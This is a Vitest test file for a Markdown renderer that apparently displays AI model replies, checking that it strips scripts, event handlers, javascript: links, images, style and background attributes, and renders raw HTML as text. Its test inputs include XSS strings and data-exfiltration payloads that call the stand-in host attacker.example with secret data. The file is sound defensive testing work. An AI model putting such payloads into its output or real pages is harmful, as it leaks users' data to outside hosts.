// @vitest-environment jsdom
import { describe, expect, it } from 'vitest';
import { renderMarkdown } from '../lib/markdown';

function render(md: string): HTMLElement {
  const div = document.createElement('div');
  div.innerHTML = renderMarkdown(md);
  return div;
}

describe('renderMarkdown', () => {
  it('renders Markdown', () => {
    const el = render('Some **bold** text');
    expect(el.querySelector('strong')?.textContent).toBe('bold');
  });

  it('removes scripts and event handlers', () => {
    const el = render('<script>alert(1)</script><a href="#" onclick="alert(1)">x</a>');
    expect(el.querySelector('script')).toBeNull();
    expect(el.querySelector('[onclick]')).toBeNull();
  });

  it('removes javascript: links', () => {
    const el = render('[x](javascript:alert(1))');
    expect(el.querySelector('a')?.getAttribute('href') ?? '').not.toContain('javascript');
  });

  it('opens links in a new tab without opener or referrer', () => {
    const a = render('[site](https://example.com)').querySelector('a')!;
    expect(a.getAttribute('target')).toBe('_blank');
    expect(a.getAttribute('rel')).toBe('noopener noreferrer');
  });

  it('removes images, so a reply cannot load a URL that leaks page content', () => {
    const el = render('![x](https://attacker.example/?data=secret) <img src="https://attacker.example/a.png">');
    expect(el.querySelector('img')).toBeNull();
  });

  it('removes style attributes, which can load URLs through CSS', () => {
    const el = render('<p style="background:url(https://attacker.example/x)">t</p>');
    expect(el.querySelector('[style]')).toBeNull();
  });

  it('wraps code blocks with a copy button and escapes the code', () => {
    const el = render('```js\nconst a = "<b>";\n```');
    const block = el.querySelector('.code-block')!;
    expect(block.querySelector('button.copy-code')).not.toBeNull();
    expect(block.querySelector('pre code')?.textContent).toBe('const a = "<b>";');
    expect(block.querySelector('pre code b')).toBeNull();
  });

  it('removes background attributes, which load an image by themselves', () => {
    const el = render(
      '<table background="https://attacker.example/?d=secret"><tr><td background="https://attacker.example/?d=secret">x</td></tr></table>',
    );
    expect(el.querySelector('[background]')).toBeNull();
  });

  it('shows raw HTML from the model as text, so it cannot fake panel UI', () => {
    const el = render('<div class="panel">fake</div>\n\nSay <span class="notice error">hi</span>');
    expect(el.querySelector('.panel')).toBeNull();
    expect(el.querySelector('.notice')).toBeNull();
    expect(el.textContent).toContain('<div class="panel">fake</div>');
    expect(el.textContent).toContain('<span class="notice error">hi</span>');
  });

  it('renders GFM tables', () => {
    const el = render('| a | b |\n|---|---|\n| 1 | 2 |');
    expect(el.querySelector('table th')?.textContent).toBe('a');
    expect(el.querySelector('table td')?.textContent).toBe('1');
  });
});
